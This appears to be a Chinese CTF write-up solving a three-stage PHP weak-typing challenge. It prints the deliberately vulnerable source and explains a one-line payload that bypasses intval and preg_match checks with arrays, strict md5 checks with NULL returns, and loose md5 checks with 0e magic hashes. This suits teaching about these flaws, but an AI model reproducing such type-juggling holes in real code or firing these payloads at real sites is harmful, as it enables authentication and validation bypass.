---
title: "[Spring Recruit] baby php：三关 PHP 弱比较，intval + md5 数组 + 0e 魔术哈希"
date: 2026-12-10 14:31:00 +0800
categories: [CTF竞赛]
tags: [PHP弱比较, intval, magic hash, md5绕过, 数组绕过, Spring Recruit]
---

一行 payload 连过三关的 PHP 弱类型题，最适合拿来把 intval、md5、魔术哈希三个老考点一次性串清楚。源码要求：a 不能有数字但 intval 后要为真、b1 != b2 但 md5 严格相等、c1 != c2 且都是字符串但 md5 弱相等。对应三条绕过：第一关传 a[]=x，数组让 preg_match 返回 false（!false 成立），非空数组的 intval 是 1，而 [0-9] 又匹配不到数组内容；第二关传 b1[]=x&b2[]=y，两个数组内容不同满足 !=，旧版 PHP 把数组喂给 md5() 都返回 NULL，NULL === NULL 通过严格比较；第三关传 c1=QNKCDZO&c2=240610708，两个 MD5 都是 0e 开头，弱比较 == 时被当成科学计数法 0，0 == 0 成立。完整请求就一行：a[]=x&b1[]=x&b2[]=y&c1=QNKCDZO&c2=240610708。文中逐关拆了每一步的类型转换，附 intval 各种输入对照表，以及一张“页面输出对应失败位置”的定位表（let's get some php / go on / nop / yee / flag），方便卡住时快速判断倒在哪一关。最后提醒这套解法依赖 PHP 5/7 旧行为，PHP 8 里数组传给 preg_match 或 md5 会直接抛 TypeError。
```
 <?php
highlight_file(__FILE__);
include_once('flag.php');
if(isset($_POST['a'])&&!preg_match('/[0-9]/',$_POST['a'])&&intval($_POST['a'])){
    if(isset($_POST['b1'])&&$_POST['b2']){
        if($_POST['b1']!=$_POST['b2']&&md5($_POST['b1'])===md5($_POST['b2'])){
            if($_POST['c1']!=$_POST['c2']&&is_string($_POST['c1'])&&is_string($_POST['c2'])&&md5($_POST['c1'])==md5($_POST['c2'])){
                echo $flag;
            }else{
                echo "yee";
            }
        }else{
            echo "nop";
        }
    }else{
        echo "go on";
    }
}else{
    echo "let's get some php";
}
?> 让我们来拿一些PHP
```
payload
```
a[]=x&b1[]=x&b2[]=y&c1=QNKCDZO&c2=240610708
```
第一关
```
if(isset($_POST['a'])&&!preg_match('/[0-9]/',$_POST['a'])&&intval($_POST['a']))
```
POST传入参数'a'并且不能是0~9里面的任意一个，然后就是intval(要转换的值)
例：
```
intval("123")    // 123
intval("12abc")  // 12
intval("abc")    // 0
intval("")       // 0
intval("-20")    // -20
```
此处的`intval($_POST['a'])`不是要求a必须等于某个特定的整数，而是要求不等于0，在 `if` 判断中，`1` 相当于 `true`。
所以用`a[]=x`可以
在php中
```
intval([])      // 0
intval(["x"])   // 1
```
最终第一关相当于：
```
true && true && true
```
第二关
```
if(isset($_POST['b1'])&&$_POST['b2']){
        if($_POST['b1']!=$_POST['b2']&&md5($_POST['b1'])===md5($_POST['b2'])){
```
b1的值不能等于b2的值，但是MD5的d1等于MD5的d2值和类型
提交`b1[]=x&b2[]=y`
php解析为
```
$_POST['b1'] = ["x"];
$_POST['b2'] = ["y"];
```
首先：
```
isset($_POST['b1'])
```
结果为 `true`。
然后：
```
$_POST['b2']
```
`b2` 是非空数组，转换成布尔值是 `true`。
接着判断：
```
$_POST['b1'] != $_POST['b2']
```
也就是：
```
["x"] != ["y"]
```
两个数组内容不同，结果为 `true`。
旧版 PHP 中，把数组传给 `md5()`：
```
md5(["x"]) // NULL
md5(["y"]) // NULL
```
所以严格比较：
```
md5($_POST['b1']) === md5($_POST['b2'])
```
实际上变成：
```
NULL === NULL
```
结果为 `true`。
这一关虽然使用了严格比较 `===`，但比较的是两个类型和值都相同的 `NULL`，而不是真正的 MD5 字符串。
第三关 `c1`、`c2`
提交：
```
c1=QNKCDZO&c2=240610708
```
普通 POST 参数会被解析为字符串：
```
$_POST['c1'] = "QNKCDZO";
$_POST['c2'] = "240610708";
```
两个字符串不相等：
```
$_POST['c1'] != $_POST['c2'] // true
```
类型都是字符串：
```
is_string($_POST['c1']) // true
is_string($_POST['c2']) // true
```
MD5 分别为：
```
0e830400451993494058024219903391
0e462097431906509019562988736854
```
虽然字符串内容不同，但代码使用弱比较：
```
md5($c1) == md5($c2)
```
两个值都会被当成科学计数法形式的数值 `0`：
```
0 == 0
```
所以结果为 `true`。
## 完整请求
```
a[]=x&b1[]=x&b2[]=y&c1=QNKCDZO&c2=240610708
```
各部分使用了不同技巧：
| 参数 | 技巧 |
| --- | --- |
| `a[]=x` | 数组导致`preg_match()`类型错误，同时非空数组的`intval()`为`1` |
| `b1[]=x`、`b2[]=y` | 两个数组不同，但旧版`md5()`都返回`NULL` |
| `c1`、`c2` | `0e`魔术哈希配合`==`弱比较 |
页面提示也能用来判断失败位置：
| 页面输出 | 失败位置 |
| --- | --- |
| `let's get some php` | `a`没通过 |
| `go on` | `b1`不存在或`b2`是假值 |
| `nop` | `b1/b2`比较没通过 |
| `yee` | `c1/c2`比较没通过 |
| flag 内容 | 全部通过 |
这个解法依赖 PHP 5/7 的旧行为。PHP 8 中，数组传给 `preg_match()` 或 `md5()` 通常会抛出 `TypeError`，不会继续完成这些判断。
